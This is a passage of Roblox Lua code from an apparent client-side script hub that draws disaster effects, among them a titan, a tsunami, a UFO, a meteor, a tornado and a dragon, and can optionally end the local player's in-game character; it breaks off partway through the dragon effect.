local Library, root, groundBelow, newPart, notify, runFx, startShake, playSound, beginAmbience, endAmbienceAfter, tween, tintScreen, redOverlay, screenFlash, addDarkSky, addLightingObj, clearAmbience, fxScreenGui, scareGhost, nukeBlast, lp, Debris, Loader = H.Library, H.root, H.groundBelow, H.newPart, H.notify, H.runFx, H.startShake, H.playSound, H.beginAmbience, H.endAmbienceAfter, H.tween, H.tintScreen, H.redOverlay, H.screenFlash, H.addDarkSky, H.addLightingObj, H.clearAmbience, H.fxScreenGui, H.scareGhost, H.nukeBlast, H.lp, H.Debris, H.Loader
	-- ==============================================================================================
	-- DISASTER EFFECTS (v7): Giant Titan, Tsunami, UFO, Extinction Meteor,
	-- Tornado, Dragon Fire, Genjutsu, Doomsday combo.
	-- Everything is drawn on the screen of each hub user (client-side). They run exactly like the Nuke:
	--   * Effects tab button  -> only you see it, nobody dies.
	--   * Admin panel button  -> every hub user in this server / all servers sees it. The receiving hub
	--     users' own characters die at the end (d.kill) - same rule as Nuke. The sender stays alive
	--     unless Library.NukeKillsSender is true (that flag controls the sender for every disaster).
	-- ==============================================================================================
	do
		local N = {}
		Library.NewFx = N
		Library.NewFxKinds = {
			titan = true, tsunami = true, ufo = true, extinction = true,
			tornado = true, dragon = true, doomsday = true, genjutsu = true,
		}
		local SMOOTH = Enum.Material.SmoothPlastic

		-- helpers -------------------------------------------------------------------------------
		function N.kill()
			local c = lp.Character
			local hum = c and c:FindFirstChildOfClass("Humanoid")
			if hum then
				pcall(function() hum.Health = 0 end)
				pcall(function() c:BreakJoints() end)
			end
		end
		function N.hold(on) -- freeze the character's own physics while an effect carries it
			local c = lp.Character
			local hum = c and c:FindFirstChildOfClass("Humanoid")
			if hum then pcall(function() hum.PlatformStand = on end) end
		end
		function N.forward() -- flat direction the camera looks at
			local cam = workspace.CurrentCamera
			local look = cam and cam.CFrame.LookVector or Vector3.new(0, 0, -1)
			local f = Vector3.new(look.X, 0, look.Z)
			if f.Magnitude < 0.01 then f = Vector3.new(0, 0, -1) end
			return f.Unit
		end
		function N.ease(a)
			a = math.clamp(a, 0, 1)
			return a * a * (3 - 2 * a)
		end
		function N.mk(list, props)
			local p = newPart(props)
			table.insert(list, p)
			return p
		end
		function N.wipe(list)
			for _, p in ipairs(list) do pcall(function() p:Destroy() end) end
			table.clear(list)
		end
		function N.cam()
			local cam = workspace.CurrentCamera
			return cam and cam.CFrame.Position or Vector3.zero
		end
		function N.steam(part, size, rate)
			local e = Instance.new("ParticleEmitter")
			e.Texture = "rbxasset://textures/particles/smoke_main.dds"
			e.Color = ColorSequence.new(Color3.fromRGB(240, 240, 240))
			e.Size = NumberSequence.new({ NumberSequenceKeypoint.new(0, size * 0.4), NumberSequenceKeypoint.new(1, size) })
			e.Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 0.5), NumberSequenceKeypoint.new(1, 1) })
			e.Lifetime = NumberRange.new(3, 5)
			e.Rate = rate or 30
			e.Speed = NumberRange.new(8, 18)
			e.SpreadAngle = Vector2.new(180, 180)
			e.Parent = part
			return e
		end
		function N.flames(part, size, rate)
			local e = Instance.new("ParticleEmitter")
			e.Texture = "rbxasset://textures/particles/fire_main.dds"
			e.Color = ColorSequence.new(Color3.fromRGB(255, 170, 40), Color3.fromRGB(255, 60, 10))
			e.LightEmission = 1
			e.Size = NumberSequence.new({ NumberSequenceKeypoint.new(0, size), NumberSequenceKeypoint.new(1, size * 0.3) })
			e.Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 0.1), NumberSequenceKeypoint.new(1, 1) })
			e.Lifetime = NumberRange.new(1.2, 2.2)
			e.Rate = rate or 40
			e.Speed = NumberRange.new(10, 30)
			e.SpreadAngle = Vector2.new(180, 180)
			e.Parent = part
			return e
		end

		-- 1) GIANT TITAN: walks in with steam + footsteps, grabs you, lifts you to its mouth ---------
		function N.titan(d)
			d = d or {}
			local hrp = root()
			if not hrp then return notify("Giant Titan", "Character not found", "Error") end
			local DUR = 18
			local dir = N.forward()
			local g0 = groundBelow(hrp.Position)
			local grabPos = hrp.Position
			local parts = {}
			local SKIN, DARK = Color3.fromRGB(196, 108, 88), Color3.fromRGB(58, 38, 32)
			local function mk(size, color, shape, mat)
				return N.mk(parts, { Size = size, Color = color, Shape = shape or Enum.PartType.Block, Material = mat or SMOOTH })
			end
			local legL, legR = mk(Vector3.new(30, 95, 34), SKIN), mk(Vector3.new(30, 95, 34), SKIN)
			local torso = mk(Vector3.new(84, 72, 42), SKIN)
			local head = mk(Vector3.new(38, 42, 38), SKIN)
			local hair = mk(Vector3.new(42, 12, 42), DARK)
			local eyeL = mk(Vector3.new(8, 5, 2), Color3.fromRGB(120, 255, 160), nil, Enum.Material.Neon)
			local eyeR = mk(Vector3.new(8, 5, 2), Color3.fromRGB(120, 255, 160), nil, Enum.Material.Neon)
			local armL, armR = mk(Vector3.new(20, 20, 20), SKIN), mk(Vector3.new(20, 20, 20), SKIN)
			local handR = mk(Vector3.new(34, 34, 34), SKIN, Enum.PartType.Ball)
			N.steam(torso, 60, 25)
			N.steam(head, 40, 25)

			local tok = beginAmbience({
				Brightness = 1.2, ClockTime = 17.2, Ambient = Color3.fromRGB(110, 85, 70),
				OutdoorAmbient = Color3.fromRGB(150, 110, 85), FogColor = Color3.fromRGB(190, 150, 120),
				FogStart = 300, FogEnd = 2400,
			}, 2)
			endAmbienceAfter(tok, DUR + 1)
			playSound("whoosh", { Volume = 3, Pitch = 0.25 })
			playSound("bass", { Volume = 4, Pitch = 0.2, Time = 3 })

			local lastStep, chomped, roared = 0, false, false
			runFx(DUR, function(t)
				local pos, k
				if t < 6 then
					pos = g0 + dir * (430 - 330 * (t / 6))
				elseif t < 11.5 then
					pos = g0 + dir * 100
				else
					pos = g0 + dir * (100 + (t - 11.5) * 45)
				end
				k = math.clamp((t - 11) / 1.5, 0, 1)
				local base = CFrame.lookAt(pos, pos - dir) * CFrame.Angles(0, math.pi * k, 0)
				local function at(x, y, z) return base:PointToWorldSpace(Vector3.new(x, y, z)) end
				local walking = t < 6 or t > 11.5
				local swing = walking and math.sin(t * 3.2) * 0.45 or 0

				legL.CFrame = base * CFrame.new(-20, 95, 0) * CFrame.Angles(swing, 0, 0) * CFrame.new(0, -47.5, 0)
				legR.CFrame = base * CFrame.new(20, 95, 0) * CFrame.Angles(-swing, 0, 0) * CFrame.new(0, -47.5, 0)
				torso.CFrame = base * CFrame.new(0, 131, 0)
				head.CFrame = base * CFrame.new(0, 188 + math.sin(t * 6.4) * 1.2, 0)
				hair.CFrame = base * CFrame.new(0, 211, 0)
				eyeL.CFrame = base * CFrame.new(-9, 190, -19.5)
				eyeR.CFrame = base * CFrame.new(9, 190, -19.5)

				local function arm(part, S, H)
					local len = math.max((H - S).Magnitude, 1)
					part.Size = Vector3.new(20, 20, len)
					part.CFrame = CFrame.lookAt((S + H) / 2, H)
				end
				local rest = at(56, 95, swing * -30)
				local mouth = at(0, 172, -34)
				local H
				if t < 6 then
					H = rest
				elseif t < 8 then
					H = rest:Lerp(grabPos, N.ease((t - 6) / 2))
				elseif t < 11 then
					H = grabPos:Lerp(mouth, N.ease((t - 8) / 3))
				else
					H = mouth:Lerp(rest, N.ease((t - 11) / 1.2))
				end
				arm(armR, at(54, 160, 0), H)
				arm(armL, at(-54, 160, 0), at(-56, 95, swing * 30))
				handR.CFrame = CFrame.new(H)

				-- footsteps + roars
				if walking then
					local step = math.floor(t * 3.2 / math.pi)
					if step ~= lastStep then
						lastStep = step
						local dist = (N.cam() - pos).Magnitude
						local prox = math.clamp(1 - dist / 500, 0.1, 1)
						playSound("boom", { Volume = 2 + 5 * prox, Pitch = 0.2 + math.random() * 0.08 })
						startShake(function(el) return (1.5 + 6 * prox) * math.max(0, 1 - el / 0.6) ^ 1.5 end, 0.6)
					end
				end
				if not roared and t > 5.6 then
					roared = true
					playSound("whoosh", { Volume = 6, Pitch = 0.2 })
					playSound("bass", { Volume = 6, Pitch = 0.15, Time = 3 })
					startShake(function(el) return 5 * math.max(0, 1 - el / 2) end, 2)
				end

				-- carry the player in the hand
				local me = root()
				if t >= 8 and t < 11 and me then
					N.hold(true)
					me.CFrame = CFrame.new(H)
					me.AssemblyLinearVelocity = Vector3.zero
				end
				if t >= 11 and not chomped then
					chomped = true
					screenFlash(2, 1.2)
					playSound("boom", { Volume = 6, Pitch = 0.3 })
					startShake(function(el) return 8 * math.max(0, 1 - el / 1.5) end, 1.5)
					redOverlay(5)
					if d.kill then
						N.hold(false)
						N.kill()
					else
						N.hold(false)
						if me then
							me.CFrame = CFrame.new(grabPos + Vector3.new(0, 4, 0))
							me.AssemblyLinearVelocity = Vector3.zero
						end
					end
				end
			end, function()
				N.hold(false)
				N.wipe(parts)
			end)
		end

		-- 2) TSUNAMI: giant wall of water comes from far away and sweeps everything --------------------
		function N.tsunami(d)
			d = d or {}
			local hrp = root()
			if not hrp then return notify("Tsunami", "Character not found", "Error") end
			local DUR, DIST, SPEED = 17, 1100, 125
			local hitT = (DIST - 30) / SPEED
			local dir = N.forward()
			local g0 = groundBelow(hrp.Position)
			local parts = {}
			local WATER = Color3.fromRGB(28, 110, 190)
			local wall = N.mk(parts, { Size = Vector3.new(1800, 240, 70), Color = WATER, Material = SMOOTH, Transparency = 0.2 })
			local back = N.mk(parts, { Size = Vector3.new(1800, 300, 200), Color = Color3.fromRGB(20, 80, 150), Material = SMOOTH, Transparency = 0.45 })
			local crest = N.mk(parts, { Size = Vector3.new(1800, 40, 120), Color = Color3.fromRGB(225, 245, 255), Material = SMOOTH, Transparency = 0.1 })
			local water = N.mk(parts, { Size = Vector3.new(5000, 2, 5000), Color = Color3.fromRGB(35, 120, 200), Material = SMOOTH, Transparency = 0.35 })
			N.steam(crest, 70, 60)

			local tok = beginAmbience({
				Brightness = 1.4, ClockTime = 15, Ambient = Color3.fromRGB(70, 90, 110),
				OutdoorAmbient = Color3.fromRGB(90, 110, 130), FogColor = Color3.fromRGB(120, 145, 170),
				FogStart = 200, FogEnd = 3000,
			}, 2)
			endAmbienceAfter(tok, DUR + 1)
			playSound("whoosh", { Volume = 4, Pitch = 0.35, Loop = true, Time = DUR - 2 })
			playSound("bass", { Volume = 5, Pitch = 0.2, Loop = true, Time = DUR - 2 })
			startShake(function(el) return 0.5 + 4 * math.clamp(el / hitT, 0, 1) ^ 2 end, hitT + 1)

			local hit, freed = false, false
			runFx(DUR, function(t)
				local dist = DIST - SPEED * t
				local c = g0 + dir * dist
				local base = CFrame.lookAt(c, c - dir)
				wall.CFrame = base * CFrame.new(0, 120, 0)
				back.CFrame = base * CFrame.new(0, 150, 100)
				crest.CFrame = base * CFrame.new(0, 250 + math.sin(t * 3) * 6, -30) * CFrame.Angles(math.rad(-20), 0, 0)
				local h = -4
				if t >= hitT then
					h = 16 * N.ease((t - hitT) / 2) * N.ease((DUR - t) / 4)
				end
				water.CFrame = CFrame.new(g0.X, g0.Y + h, g0.Z)

				local me = root()
				if t >= hitT and not hit then
					hit = true
					screenFlash(1.5, 1.5)
					playSound("boom", { Volume = 9, Pitch = 0.3 })
					startShake(function(el) return 18 * math.max(0, 1 - el / 5) end, 5)
					tintScreen(Color3.fromRGB(70, 140, 255), 7, -0.3)
					addLightingObj("BlurEffect", { Size = 16 })
					N.hold(true)
				end
				if hit and t < hitT + 3.2 and me then
					me.AssemblyLinearVelocity = dir * 140 + Vector3.new(0, 25 + 10 * math.sin(t * 6), 0)
					me.CFrame = me.CFrame * CFrame.Angles(0.06, 0.1, 0.03)
				end
				if hit and not freed and t >= hitT + 3.2 then
					freed = true
					N.hold(false)
					if d.kill then
						N.kill()
					end
				end
			end, function()
				N.hold(false)
				N.wipe(parts)
			end)
		end

		-- 4) ALIEN INVASION / UFO BEAM: mothership, tractor beam lifts you, then drop or kill ------------
		function N.ufo(d)
			d = d or {}
			local hrp = root()
			if not hrp then return notify("UFO", "Character not found", "Error") end
			local DUR, SHIPY = 17, 280
			local pos0 = hrp.Position
			local g0 = groundBelow(pos0)
			local parts, lights = {}, {}
			local function disc(h, diam, color, mat, tr)
				return N.mk(parts, { Shape = Enum.PartType.Cylinder, Size = Vector3.new(h, diam, diam), Color = color, Material = mat or SMOOTH, Transparency = tr or 0 })
			end
			local ship = disc(16, 330, Color3.fromRGB(90, 95, 105), Enum.Material.Metal)
			local glow = disc(4, 220, Color3.fromRGB(120, 255, 200), Enum.Material.Neon)
			local dome = N.mk(parts, { Shape = Enum.PartType.Ball, Size = Vector3.new(120, 120, 120), Color = Color3.fromRGB(140, 230, 240), Material = SMOOTH, Transparency = 0.35 })
			local beam = disc(100, 90, Color3.fromRGB(140, 255, 170), Enum.Material.Neon, 1)
			local ring = disc(1, 100, Color3.fromRGB(190, 255, 200), Enum.Material.Neon, 0.3)
			for i = 1, 14 do
				lights[i] = N.mk(parts, { Shape = Enum.PartType.Ball, Size = Vector3.new(14, 14, 14), Color = Color3.fromRGB(255, 60, 60), Material = Enum.Material.Neon })
			end
			local upright = CFrame.Angles(0, 0, math.rad(90))

			local tok = beginAmbience({
				Brightness = 0.5, ClockTime = 0, Ambient = Color3.fromRGB(20, 40, 35),
				OutdoorAmbient = Color3.fromRGB(25, 45, 40), FogColor = Color3.fromRGB(10, 25, 20),
				FogStart = 200, FogEnd = 3000,
			}, 2)
			endAmbienceAfter(tok, DUR + 1)
			playSound("bass", { Volume = 4, Pitch = 0.4, Loop = true, Time = DUR - 1 })
			playSound("ping", { Volume = 2, Pitch = 0.4, Loop = true, Time = DUR - 1 })
			playSound("whoosh", { Volume = 3, Pitch = 0.5 })
			startShake(function(el) return el < 4 and 1.5 or 0.6 end, 12)

			local beamOn, released = false, false
			runFx(DUR, function(t)
				local y = SHIPY + 650 * (1 - N.ease(t / 3.5))
				if t > 12.5 then y = SHIPY + (t - 12.5) ^ 2 * 120 end
				y += math.sin(t * 1.3) * 5
				local c = Vector3.new(pos0.X, g0.Y + y, pos0.Z)
				ship.CFrame = CFrame.new(c) * upright
				glow.CFrame = CFrame.new(c - Vector3.new(0, 9, 0)) * upright
				dome.CFrame = CFrame.new(c + Vector3.new(0, 24, 0))
				for i, l in ipairs(lights) do
					local a = t * 1.2 + i * math.pi * 2 / #lights
					l.CFrame = CFrame.new(c + Vector3.new(math.cos(a) * 150, -6, math.sin(a) * 150))
					l.Color = ((math.floor(t * 4) + i) % 2 == 0) and Color3.fromRGB(255, 60, 60) or Color3.fromRGB(80, 255, 120)
				end

				local on = t >= 4 and t < 12.5
				if on and not beamOn then
					beamOn = true
					tintScreen(Color3.fromRGB(150, 255, 170), 8.5, -0.2)
					playSound("whoosh", { Volume = 3, Pitch = 0.7, Time = 3 })
				end
				if on then
					local bottom = c.Y - 10
					local h = math.max(bottom - g0.Y, 1)
					beam.Transparency = 0.55 + math.sin(t * 8) * 0.05
					beam.Size = Vector3.new(h, 90, 90)
					beam.CFrame = CFrame.new(pos0.X, g0.Y + h / 2, pos0.Z) * upright
					local pr = 90 + math.sin(t * 6) * 12
					ring.Size = Vector3.new(1, pr, pr)
					ring.CFrame = CFrame.new(pos0.X, g0.Y + 0.4, pos0.Z) * upright
					ring.Transparency = 0.3
				else
					beam.Transparency = 1
					ring.Transparency = 1
				end

				local me = root()
				if t >= 4.5 and t < 9.5 and me then
					local rise = 140 * N.ease((t - 4.5) / 5)
					N.hold(true)
					me.CFrame = CFrame.new(pos0 + Vector3.new(0, rise, 0)) * CFrame.Angles(0, t * 3, 0)
					me.AssemblyLinearVelocity = Vector3.zero
				end
				if t >= 9.5 and not released then
					released = true
					N.hold(false)
					if d.kill then
						screenFlash(3, 1.5)
						playSound("boom", { Volume = 5, Pitch = 0.6 })
						N.kill()
					end
				end
			end, function()
				N.hold(false)
				N.wipe(parts)
			end)
		end

		-- 5) EXTINCTION: one huge meteor, white flash, 360 degree fire wave --------------------------
		function N.extinction(d)
			d = d or {}
			local hrp = root()
			if not hrp then return notify("Extinction", "Character not found", "Error") end
			local DUR, FALL = 15, 8
			local dir = N.forward()
			local g0 = groundBelow(hrp.Position)
			local target = g0 + dir * 320
			local start = target + dir * 900 + Vector3.new(0, 1500, 0)
			local vdir = (target - start).Unit
			local parts, walls = {}, {}
			local core = N.mk(parts, { Shape = Enum.PartType.Ball, Size = Vector3.new(260, 260, 260), Color = Color3.fromRGB(70, 30, 20), Material = Enum.Material.Slate })
			local aura = N.mk(parts, { Shape = Enum.PartType.Ball, Size = Vector3.new(320, 320, 320), Color = Color3.fromRGB(255, 120, 30), Material = Enum.Material.Neon, Transparency = 0.55 })
			local trail = N.mk(parts, { Size = Vector3.new(150, 150, 900), Color = Color3.fromRGB(255, 110, 30), Material = Enum.Material.Neon, Transparency = 0.45 })
			local trail2 = N.mk(parts, { Size = Vector3.new(70, 70, 1100), Color = Color3.fromRGB(255, 240, 200), Material = Enum.Material.Neon, Transparency = 0.3 })
			N.flames(core, 120, 60)
			for i = 1, 36 do
				walls[i] = N.mk(parts, { Size = Vector3.new(90, 140, 18), Color = Color3.fromRGB(255, 140, 40), Material = Enum.Material.Neon, Transparency = 1 })
			end

			beginAmbience({
				Brightness = 1.2, ClockTime = 17, Ambient = Color3.fromRGB(95, 55, 40),
				OutdoorAmbient = Color3.fromRGB(130, 70, 45), FogColor = Color3.fromRGB(180, 100, 60),
				FogStart = 300, FogEnd = 3500,
			}, 2)
			playSound("bass", { Volume = 5, Pitch = 0.15, Loop = true, Time = FALL })
			playSound("whoosh", { Volume = 4, Pitch = 0.25, Loop = true, Time = FALL })
			startShake(function(el) return 0.4 + 3.5 * math.clamp(el / FALL, 0, 1) ^ 2 end, FALL)

			local boomed, waveHit = false, false
			runFx(DUR, function(t)
				if t < FALL then
					local pos = start:Lerp(target, (t / FALL) ^ 2)
					core.CFrame = CFrame.new(pos) * CFrame.Angles(t * 0.5, t * 0.3, 0)
					aura.CFrame = CFrame.new(pos)
					trail.CFrame = CFrame.lookAt(pos - vdir * 450, pos)
					trail2.CFrame = CFrame.lookAt(pos - vdir * 550, pos)
				else
					local e = t - FALL
					if not boomed then
						boomed = true
						core.Transparency, trail.Transparency, trail2.Transparency = 1, 1, 1
						screenFlash(8, 5)
						playSound("boom", { Volume = 10, Pitch = 0.25 })
						playSound("boom", { Volume = 10, Pitch = 0.4 })
						playSound("boom", { Volume = 9, Pitch = 0.6 })
						playSound("bass", { Volume = 10, Pitch = 0.15, Time = 5 })
						startShake(function(el) return 22 * math.max(0, 1 - el / 7) ^ 1.2 end, 7)
						local t2 = beginAmbience({
							Brightness = 3, ClockTime = 14, Ambient = Color3.fromRGB(255, 150, 70),
							OutdoorAmbient = Color3.fromRGB(255, 140, 60), FogColor = Color3.fromRGB(255, 120, 40),
							FogStart = 0, FogEnd = 1200,
						}, 0.2)
						endAmbienceAfter(t2, 6.5)
						redOverlay(5)
						for _, r in ipairs({ 0, 0.25, 0.5, 0.8 }) do
							task.delay(r, function()
								local ringP = newPart({
									Shape = Enum.PartType.Cylinder, Size = Vector3.new(14, 8, 8),
									CFrame = CFrame.new(target) * CFrame.Angles(0, 0, math.rad(90)),
									Color = r == 0 and Color3.new(1, 1, 1) or Color3.fromRGB(255, 160, 50), Transparency = 0.1,
								})
								tween(ringP, 5, { Size = Vector3.new(14, 3200, 3200), Transparency = 1 })
								Debris:AddItem(ringP, 5.2)
							end)
						end
					end
					-- fireball
					aura.CFrame = CFrame.new(target + Vector3.new(0, 60, 0))
					local fs = 320 + 1200 * N.ease(e / 3.5)
					aura.Size = Vector3.new(fs, fs, fs)
					aura.Transparency = 0.1 + 0.8 * N.ease(e / 4.5)
					-- 360 degree fire wall
					local rad = 300 * e ^ 1.15
					for i, w in ipairs(walls) do
						local a = i / #walls * math.pi * 2
						local out = Vector3.new(math.cos(a), 0, math.sin(a))
						local p = target + out * rad + Vector3.new(0, 70, 0)
						w.CFrame = CFrame.lookAt(p, p + out)
						w.Transparency = math.clamp(0.25 + e / 7, 0, 1)
					end
					local me = root()
					if not waveHit and me and (me.Position - target).Magnitude <= rad then
						waveHit = true
						if d.kill then
							N.kill()
						else
							me.AssemblyLinearVelocity = -dir * 120 + Vector3.new(0, 70, 0)
						end
					end
				end
			end, function()
				N.wipe(parts)
			end)
		end

		-- 7) TORNADO: giant funnel comes, lifts you in the air, then slams you down -----------------
		function N.tornado(d)
			d = d or {}
			local hrp = root()
			if not hrp then return notify("Tornado", "Character not found", "Error") end
			local DUR, LAYERS, LH = 18, 24, 20
			local dir = N.forward()
			local side = Vector3.new(-dir.Z, 0, dir.X)
			local g0 = groundBelow(hrp.Position)
			local parts, layers, debris = {}, {}, {}
			for i = 1, LAYERS do
				local k = i / LAYERS
				local r = 14 + (k ^ 1.7) * 150
				layers[i] = {
					r = r, h = (i - 1) * LH + 10, k = k,
					p = N.mk(parts, {
						Shape = Enum.PartType.Cylinder, Size = Vector3.new(LH * 1.2, r * 2, r * 2),
						Color = Color3.fromRGB(110 - math.floor(35 * k), 100 - math.floor(30 * k), 90 - math.floor(25 * k)),
						Material = SMOOTH, Transparency = 0.45 + 0.3 * k,
					}),
					s = N.mk(parts, { Size = Vector3.new(3, LH, r * 0.7), Color = Color3.fromRGB(45, 40, 36), Material = SMOOTH, Transparency = 0.2 }),
					speed = 2.2 - k, a0 = math.random() * 6.28,
				}
			end
			for i = 1, 40 do
				debris[i] = {
					p = N.mk(parts, { Size = Vector3.new(4 + math.random() * 10, 4 + math.random() * 8, 4 + math.random() * 10), Color = Color3.fromRGB(90 + math.random(40), 70 + math.random(30), 50), Material = Enum.Material.Wood }),
					l = math.random(2, LAYERS), a = math.random() * 6.28, sp = 2 + math.random() * 2,
				}
			end
			N.steam(layers[1].p, 70, 40)

			local tok = beginAmbience({
				Brightness = 0.9, ClockTime = 16, Ambient = Color3.fromRGB(70, 80, 70),
				OutdoorAmbient = Color3.fromRGB(85, 95, 85), FogColor = Color3.fromRGB(110, 120, 105),
				FogStart = 100, FogEnd = 900,
			}, 2)
			endAmbienceAfter(tok, DUR + 1)
			playSound("whoosh", { Volume = 6, Pitch = 0.55, Loop = true, Time = DUR - 1 })
			playSound("bass", { Volume = 3, Pitch = 0.25, Loop = true, Time = DUR - 1 })
			startShake(function(el) return 0.5 + 2.5 * math.clamp(el / 7, 0, 1) end, 14)

			local caught, catchT, released = false, 0, false
			local tpos = g0
			runFx(DUR, function(t)
				local a = math.clamp(t / 7, 0, 1)
				tpos = g0 + dir * (420 * (1 - a) + math.max(t - 7, 0) * 12) + side * math.sin(t * 1.3) * 30 * (1 - a)
				local fade = released and N.ease((t - catchT - 6) / 3) or 0
				for i, L in ipairs(layers) do
					local off = Vector3.new(math.sin(t * 2.1 + i * 0.35) * L.k * 14, 0, math.cos(t * 1.7 + i * 0.4) * L.k * 14)
					local c = tpos + Vector3.new(0, L.h, 0) + off
					L.p.CFrame = CFrame.new(c) * CFrame.Angles(0, 0, math.rad(90))
					local ang = L.a0 + t * L.speed
					local sp = c + Vector3.new(math.cos(ang), 0, math.sin(ang)) * (L.r + 0.5)
					local tang = Vector3.new(-math.sin(ang), 0, math.cos(ang))
					L.s.CFrame = CFrame.lookAt(sp, sp + tang)
					L.p.Transparency = math.clamp(0.45 + 0.3 * L.k + fade, 0, 1)
					L.s.Transparency = math.clamp(0.2 + fade, 0, 1)
				end
				for _, D in ipairs(debris) do
					local L = layers[D.l]
					local ang = D.a + t * D.sp
					D.p.CFrame = CFrame.new(tpos + Vector3.new(math.cos(ang) * (L.r + 8), L.h, math.sin(ang) * (L.r + 8))) * CFrame.Angles(t * 2, ang, 0)
					D.p.Transparency = fade
				end

				local me = root()
				if not caught and t >= 6.2 and me then
					caught, catchT = true, t
					N.hold(true)
					screenFlash(0.6, 1)
				end
				if caught and not released and me then
					local e = t - catchT
					if e < 6 then
						local th = t * 7
						local rad = 35 + 20 * math.sin(t * 2)
						local hgt = 20 + 230 * N.ease(e / 4)
						me.CFrame = CFrame.new(tpos + Vector3.new(math.cos(th) * rad, hgt, math.sin(th) * rad)) * CFrame.Angles(t * 4, t * 6, 0)
						me.AssemblyLinearVelocity = Vector3.zero
					else
						released = true
						N.hold(false)
						local out = Vector3.new(me.Position.X - tpos.X, 0, me.Position.Z - tpos.Z)
						out = out.Magnitude > 0.1 and out.Unit or dir
						me.AssemblyLinearVelocity = out * 120 + Vector3.new(0, -250, 0)
						startShake(function(el) return 8 * math.max(0, 1 - el / 1.2) end, 1.2)
						if d.kill then
							task.delay(0.9, N.kill)
						end
					end
				end
			end, function()
				N.hold(false)
				N.wipe(parts)
			end)
		end

		-- 8) DRAGON FIRE: giant dragon flies in and burns everything with its breath -----------------
		function N.dragon(d)
			d = d or {}
			local hrp = root()
			if not hrp then return notify("Dragon", "Character not found", "Error") end
			local DUR = 18
			local dir = N.forward()
			local side = Vector3.new(-dir.Z, 0, dir.X)
			local g0 = groundBelow(hrp.Position)
			local parts, flames, burnFire = {}, {}, nil
			local SC, MEM = Color3.fromRGB(90, 20, 20), Color3.fromRGB(150, 50, 25)
			local function mk(size, color, mat, tr) return N.mk(parts, { Size = size, Color = color, Material = mat or SMOOTH, Transparency = tr or 0 }) end
			local body = mk(Vector3.new(36, 34, 150), SC)
			local neck = { mk(Vector3.new(22, 22, 40), SC), mk(Vector3.new(22, 22, 40), SC), mk(Vector3.new(22, 22, 40), SC) }
			local head = mk(Vector3.new(26, 22, 46), SC)
			local jaw = mk(Vector3.new(22, 8, 36), SC)
			local hornL, hornR = mk(Vector3.new(5, 5, 30), Color3.fromRGB(230, 220, 200)), mk(Vector3.new(5, 5, 30), Color3.fromRGB(230, 220, 200))
			local eyeL = mk(Vector3.new(5, 4, 3), Color3.fromRGB(255, 220, 40), Enum.Material.Neon)
			local eyeR = mk(Vector3.new(5, 4, 3), Color3.fromRGB(255, 220, 40), Enum.Material.Neon)
			local wingL, wingR = mk(Vector3.new(150, 4, 80), MEM, nil, 0.1), mk(Vector3.new(150, 4, 80), MEM, nil, 0.1)
			local tail = { mk(Vector3.new(24, 24, 40), SC), mk(Vector3.new(18, 18, 35), SC), mk(Vector3.new(13, 13, 32), SC), mk(Vector3.new(8, 8, 30), SC) }

			local tok = beginAmbience({
				Brightness = 0.8, ClockTime = 17.5, Ambient = Color3.fromRGB(100, 50, 35),
				OutdoorAmbient = Color3.fromRGB(140, 60, 40), FogColor = Color3.fromRGB(170, 80, 50),
				FogStart = 200, FogEnd = 2500,
			}, 2)
			endAmbienceAfter(tok, DUR + 1)
			playSound("whoosh", { Volume = 6, Pitch = 0.2 })
			playSound("bass", { Volume = 6, Pitch = 0.15, Time = 3 })
			startShake(function(el) return el < 4 and 2 * (1 - el / 4) + 0.5 or 0.4 end, 6)

			local A = g0 + dir * 170 + Vector3.new(0, 140, 0)
			local S0 = A + dir * 500 + side * 300 + Vector3.new(0, 150, 0)
			local breathing, burned, killed, spawnAcc = false, false, false, 0
			local ground = {}
			runFx(DUR, function(t, dt)
				local pos = S0:Lerp(A, N.ease(t / 4))
				if t > 12 then pos = A + Vector3.new(dir.X * (t - 12) * 30, (t - 12) ^ 2 * 40, dir.Z * (t - 12) * 30) end
				pos += Vector3.new(0, math.sin(t * 2) * 6, 0)
				local base = CFrame.lookAt(pos, g0 + Vector3.new(0, 20, 0))
				body.CFrame = base
				for i, n in ipairs(neck) do
					n.CFrame = base * CFrame.new(0, 14 + (i - 1) * 16, -90 - (i - 1) * 30) * CFrame.Angles(math.rad(-20), 0, 0)
				end
				local open = (t > 4 and t < 12) and 0.5 or 0.1
				head.CFrame = base * CFrame.new(0, 60, -180) * CFrame.Angles(math.rad(15), 0, 0)
				jaw.CFrame = base * CFrame.new(0, 48, -185) * CFrame.Angles(open, 0, 0)
				hornL.CFrame = base * CFrame.new(-9, 72, -168) * CFrame.Angles(math.rad(-35), 0, 0)
				hornR.CFrame = base * CFrame.new(9, 72, -168) * CFrame.Angles(math.rad(-35), 0, 0)
				eyeL.CFrame = base * CFrame.new(-9, 64, -203)
				eyeR.CFrame = base * CFrame.new(9, 64, -203)
				local flap = math.sin(t * 2.6) * 0.55
				wingL.CFrame = base * CFrame.new(-18, 18, 0) * CFrame.Angles(0, 0, flap) * CFrame.new(-75, 0, 0)
				wingR.CFrame = base * CFrame.new(18, 18, 0) * CFrame.Angles(0, 0, -flap) * CFrame.new(75, 0, 0)
				for i, tl in ipairs(tail) do
					local z = 95 + (i - 1) * 27 + 20
					tl.CFrame = base * CFrame.new(math.sin(t * 2 + i) * 6 * i, -3 * i, z)
				end

				local me = root()
				local target = me and me.Position or g0
				local mouthPos = base:PointToWorldSpace(Vector3.new(0, 50, -205))
				if t >= 4.5 and t < 12 then
					if not breathing then
						breathing = true
						playSound("whoosh", { Volume = 6, Pitch = 0.7, Loop = true, Time = 7 })
						playSound("boom", { Volume = 5, Pitch = 0.4 })
					end
					spawnAcc += dt * 45
					while spawnAcc >= 1 do
						spawnAcc -= 1
						local f = newPart({ Shape = Enum.PartType.Ball, Size = Vector3.new(8, 8, 8), Color = Color3.fromRGB(255, 200, 50), Transparency = 0.1 })
						table.insert(parts, f)
						table.insert(flames, { p = f, born = t, sp = Vector3.new((math.random() - 0.5) * 40, (math.random() - 0.5) * 16, (math.random() - 0.5) * 40) })
					end
				end
				for i = #flames, 1, -1 do
					local F = flames[i]
					local age = (t - F.born) / 0.9
					if age >= 1 or not F.p.Parent then
						pcall(function() F.p:Destroy() end)
						table.remove(flames, i)
					else
						F.p.CFrame = CFrame.new(mouthPos:Lerp(target + F.sp, age))
						local s = 8 + 42 * age
						F.p.Size = Vector3.new(s, s, s)
						F.p.Color = Color3.fromRGB(255, math.floor(210 - 150 * age), math.floor(50 - 40 * age))
						F.p.Transparency = 0.1 + 0.8 * age
					end
				end
				if t >= 5.3 and t < 12.5 then
					if #ground == 0 then
